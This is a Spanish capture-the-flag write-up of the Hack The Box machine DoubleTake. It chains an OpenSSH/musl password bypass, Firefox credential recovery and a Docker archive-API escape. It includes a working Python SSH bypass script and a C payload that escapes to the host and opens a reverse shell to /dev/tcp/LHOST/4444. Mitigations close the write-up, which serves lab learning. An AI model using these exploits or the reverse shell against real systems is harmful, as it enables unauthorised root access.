---
Estado: Completada
Plataforma: HackTheBox
SO: Linux (Alpine en contenedor + Ubuntu en host)
Dificultad: Easy
VectorInicial: CVE-2026-123158 (OpenSSH + musl)
ServicioInicial: SSH 22/TCP
Privesc: CVE-2026-41567 (Docker archive API → xz como host root)
Tecnicas:
  - SSH password bypass
  - Firefox credential recovery
  - HTTP Basic Auth
  - Docker escape
Herramientas: gomap 2.6.0, Python Paramiko, curl, gcc, tar, xz
Fecha: 2026-11-30
---
<img width="352" alt="DoubleTake" src="img/doubletake.png" />

# DoubleTake — Hack The Box

## Resumen

DoubleTake es una máquina Linux de dificultad Easy. El acceso inicial se
obtiene explotando `CVE-2026-123158`, un bypass de autenticación de OpenSSH
cuando el servidor usa musl y una cuenta bloqueada tiene `*` en `/etc/shadow`.

La cuenta `alpine` permite acceder al contenedor. Dentro del contenedor hay un
perfil de Firefox con las credenciales de la aplicación Zentara. El endpoint
de despliegue de Zentara reenvía los archivos al Docker Engine. La versión
Docker 29.5.0 es vulnerable a `CVE-2026-41567`: al procesar un archivo
comprimido, el daemon resuelve `xz` desde el overlay del contenedor. Al
reemplazar ese binario por un payload, Docker lo ejecuta con privilegios de
root del host.

## Ficha técnica

| Dato | Valor |
| --- | --- |
| IP | `10.129.152.182` |
| Hostname | `doubletake.htb` |
| Sistema | Linux |
| Dificultad | Easy |
| Servicios | SSH 22/TCP, HTTP 80/TCP |
| Aplicación | Zentara |
| SSH | OpenSSH 10.6 sobre Alpine/musl |
| Docker | 29.5.0 |

## Flags

| Flag | Ubicación | Valor |
| --- | --- | --- |
| Usuario | `/home/bob/user.txt` | `[flag omitida]` |
| Root | `/root/root.txt` | `[flag omitida]` |

## Resumen de la cadena

```text
10.129.152.182:22
  → CVE-2026-123158 con contraseña de 300 bytes
  → shell como alpine dentro del contenedor
  → Firefox logins.json
  → bob:CorrectHorseBatteryStaple
  → Zentara HTTP Basic Auth
  → /deploy y Docker 29.5.0
  → reemplazar /usr/bin/xz en el contenedor
  → subir un segundo .tar.xz
  → xz troyanizado ejecutado como root del host
  → /root/root.txt
```

## 1. Reconocimiento

### 1.1 Escaneo de puertos

Se utilizó GoMap, disponible localmente en versión 2.6.0:

```bash
gomap -s -p 22,80 10.129.152.182
```

Resultado:

```text
22/tcp open  ssh   OpenSSH 10.6
80/tcp open  http  Nginx 1.24.0
```

La respuesta inicial del puerto 80 fue:

```http
HTTP/1.1 401 UNAUTHORIZED
Server: nginx/1.24.0 (Ubuntu)
WWW-Authenticate: Basic realm="Zentara"
```

Sin credenciales, la aplicación web no era todavía accesible.

### 1.2 Banner SSH

```bash
nc -nv 10.129.152.182 22
```

El servicio anuncia:

```text
SSH-2.0-OpenSSH_10.6
```

La combinación OpenSSH 10.6 + Alpine/musl era indicativa de
`CVE-2026-123158`.

## 2. Acceso inicial: CVE-2026-123158

### 2.1 Causa

La vulnerabilidad se produce por la combinación de varios comportamientos:

1. Las cuentas sin contraseña válida pueden tener `*` en `/etc/shadow`.
2. musl limita las claves usadas por `crypt()` a 256 bytes.
3. Una contraseña superior a ese límite hace que musl devuelva literalmente
   `*`.
4. OpenSSH compara el resultado de `crypt()` con el valor almacenado de la
   cuenta.
5. En determinadas condiciones, `*` coincide con `*` y la autenticación es
   aceptada.

El bypass necesita dos intentos de autenticación dentro de la misma conexión
SSH. El primer intento prepara la caché interna de salt; el segundo consigue
la comparación vulnerable.

### 2.2 Exploit con Paramiko

El siguiente script realiza dos intentos sobre un mismo transporte SSH:

```python
#!/usr/bin/env python3
import paramiko
import socket
import sys

host = sys.argv[1]
username = sys.argv[2]
command = sys.argv[3] if len(sys.argv) > 3 else "id"
password = "A" * 300

sock = socket.create_connection((host, 22), timeout=10)
sock.settimeout(None)

transport = paramiko.Transport(sock)
transport.banner_timeout = 10
transport.auth_timeout = 10
transport.connect()

authenticated = False
for attempt in range(2):
    try:
        transport.auth_password(username, password)
        print(f"[+] autenticado en el intento {attempt + 1}")
        authenticated = True
        break
    except paramiko.AuthenticationException:
        print(f"[-] rechazo esperado en el intento {attempt + 1}")

if not authenticated:
    raise SystemExit("[-] no se obtuvo autenticación")

channel = transport.open_session()
channel.exec_command(command)
print(channel.recv(65535).decode(errors="replace"))
transport.close()
```

Ejecución:

```bash
python3 sshole.py 10.129.152.182 alpine \
  'id; hostname; cat /etc/os-release'
```

Resultado:

```text
[-] rechazo esperado en el intento 1
[+] autenticado en el intento 2
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
7f906e0ee8ec
NAME="Alpine Linux"
ID=alpine
VERSION_ID=3.22.8
```

La shell estaba dentro de un contenedor Alpine:

```bash
ls -la /.dockerenv
```

## 3. Recuperación de credenciales desde Firefox

### 3.1 Localización del perfil

Desde la shell de `alpine`:

```bash
find /home/alpine -maxdepth 5 -type f 2>/dev/null
```

Archivos relevantes:

```text
/home/alpine/.mozilla/firefox/profiles.ini
/home/alpine/.mozilla/firefox/zentara.default/logins.json
/home/alpine/.mozilla/firefox/zentara.default/key4.db
/home/alpine/.mozilla/firefox/zentara.default/cert9.db
```

El archivo `logins.json` contiene una entrada para el servicio interno:

```json
{
  "hostname": "http://172.17.0.1",
  "httpRealm": "Zentara",
  "encryptedUsername": "Ym9i",
  "encryptedPassword": "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
  "encType": 0
}
```

El campo `encType` vale `0`, por lo que no era necesario descifrar una base
de datos NSS protegida por contraseña maestra. Solo había que decodificar
Base64:

```bash
echo Ym9i | base64 -d
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d
```

Credenciales recuperadas:

```text
Usuario:  bob
Password: CorrectHorseBatteryStaple
```

El hostname `172.17.0.1` corresponde al gateway de la red Docker, es decir,
el host que expone la aplicación Zentara.

## 4. Flag de usuario

La credencial recuperada permite autenticarse por SSH como `bob`:

```bash
ssh bob@10.129.152.182
```

Comprobación:

```bash
id
cat /home/bob/user.txt
```

Resultado:

```text
uid=1001(bob) gid=1001(bob) groups=1001(bob)
[flag omitida]
```

## 5. Enumeración de Zentara

### 5.1 Acceso web

```bash
curl -u 'bob:CorrectHorseBatteryStaple' \
  http://10.129.152.182/
```

La aplicación devuelve `200 OK` y muestra la plataforma Zentara.

El menú expone varias rutas:

```text
/agents
/files
/deploy
/usage
/status
/docs
/settings
```

### 5.2 Estado de la plataforma

La página `/status` revela:

```text
Docker 29.5.0
```

La página `/docs` confirma que el endpoint de despliegue reenvía los
archivos al Docker Engine mediante una petición equivalente a:

```text
PUT /containers/<container_id>/archive
```

También indica que los archivos `.tar.xz` se descomprimen en el servidor.
Esta combinación identifica la ruta de `CVE-2026-41567`.

### 5.3 Endpoint de despliegue

La página `/deploy` acepta:

- `.tar`
- `.tar.gz`
- `.tar.xz`

Además permite seleccionar el destino de extracción mediante el parámetro
`workspace`.

La prueba de funcionamiento del endpoint fue:

```bash
curl -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.152.182/deploy
```

## 6. Escalada: CVE-2026-41567

### 6.1 Causa

Docker 29.5.0 resuelve los binarios de descompresión desde el sistema de
archivos overlay del contenedor en lugar de resolverlos únicamente desde el
host. Cuando el daemon procesa un archivo comprimido enviado a
`/containers/<id>/archive`, puede ejecutar un `xz` controlado por el
contenedor.

El daemon Docker corre como root en el host. Por tanto, el binario
`/usr/bin/xz` modificado se ejecuta con los privilegios del daemon.

### 6.2 Payload `xz`

El payload monta `proc`, entra en la raíz del proceso 1 del host y abre una
shell reversa:

```c
#include <unistd.h>
#include <sys/mount.h>

int main(void) {
    mount("proc", "/proc", "proc", 0, NULL);
    if (chroot("/proc/1/root") != 0)
        return 1;

    chdir("/");
    execl(
        "/bin/bash",
        "bash",
        "-c",
        "bash -i >& /dev/tcp/LHOST/4444 0>&1",
        NULL
    );
    return 1;
}
```

En el laboratorio, `LHOST` fue la IP de la VPN HTB.

Compilación estática:

```bash
gcc -static -O2 -o xz xz.c
file xz
```

La compilación estática es importante porque el binario se ejecutará en el
entorno del host y no debe depender de librerías del contenedor Alpine.

### 6.3 Primer archivo: reemplazar `xz`

El árbol del archivo debe colocar el binario en `/usr/bin/xz`:

```bash
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz

cd pkg
tar cf ../plant.tar usr/bin/xz
cd ..
```

El archivo se sube al workspace raíz del contenedor:

```bash
curl -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.152.182/deploy
```

Respuesta observada:

```json
{
  "status": "success",
  "deployment": {
    "filename": "plant.tar",
    "workspace": "/",
    "status": "success"
  }
}
```

### 6.4 Segundo archivo: activar el binario

Se crea un archivo `.tar.xz` pequeño para forzar al Docker Engine a invocar
`xz`:

```bash
printf 'x\n' > t
tar cf - t | xz > trigger.tar.xz
```

Se inicia un listener en el equipo atacante:

```bash
nc -lvnp 4444
```

Después se sube el archivo comprimido:

```bash
curl -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.152.182/deploy
```

La conexión reversa llegó como root:

```text
root@doubletake:/# id
uid=0(root) gid=0(root) groups=0(root)
```

## 7. Flag de root

Desde la shell root:

```bash
cat /root/root.txt
```

Resultado:

```text
[flag omitida]
```

## 8. Resumen de vulnerabilidades

| Fase | Vulnerabilidad | Impacto |
| --- | --- | --- |
| Acceso inicial | `CVE-2026-123158` | Bypass de autenticación SSH como `alpine` |
| Exposición de secretos | Firefox `logins.json` con `encType: 0` | Recuperación de credenciales web |
| Escalada | `CVE-2026-41567` | Ejecución de un binario del contenedor como root del host |

## 9. Mitigaciones

- Actualizar OpenSSH a una versión corregida y evitar que cuentas de sistema
  bloqueadas entren en el flujo de comparación de contraseñas.
- Activar PAM cuando corresponda y restringir `PasswordAuthentication`.
- No distribuir perfiles Firefox con credenciales guardadas sin contraseña
  maestra.
- Actualizar Docker Engine a una versión que no resuelva binarios de
  descompresión desde el overlay del contenedor.
- No permitir que usuarios de la aplicación controlen libremente el destino
  y el contenido de archivos enviados al Docker API.
- Ejecutar el servicio de despliegue con un daemon/rootless o con privilegios
  mínimos.
- Aplicar allowlists estrictas de rutas, nombres de archivo y formatos de
  archivo.

## 10. Lecciones

- Un fallo de autenticación SSH que necesita dos intentos debe reproducirse
  sobre el mismo transporte; dos conexiones independientes pueden producir un
  falso negativo.
- `logins.json` no siempre implica cifrado útil: `encType` y la presencia de
  contraseña maestra determinan si hace falta NSS/Firefox Decrypt.
- Las páginas de documentación y estado pueden revelar el backend exacto y
  convertir una superficie web aparentemente sencilla en una pista de
  explotación.
- En un endpoint Docker de extracción, el formato comprimido no es solo una
  cuestión de transferencia: determina qué binario ejecuta el daemon.

## Referencias

- [CVE-2026-123158 — OpenSSH/musl password authentication bypass](https://www.cve.org/CVERecord?id=CVE-2026-123158)
- [CVE-2026-41567 — Docker archive decompression binary resolution](https://access.redhat.com/security/cve/cve-2026-41567)
- [firefox_decrypt](https://github.com/unode/firefox_decrypt)
- [Imágenes HTB y notas de DoubleTake](https://www.hackthebox.com/)
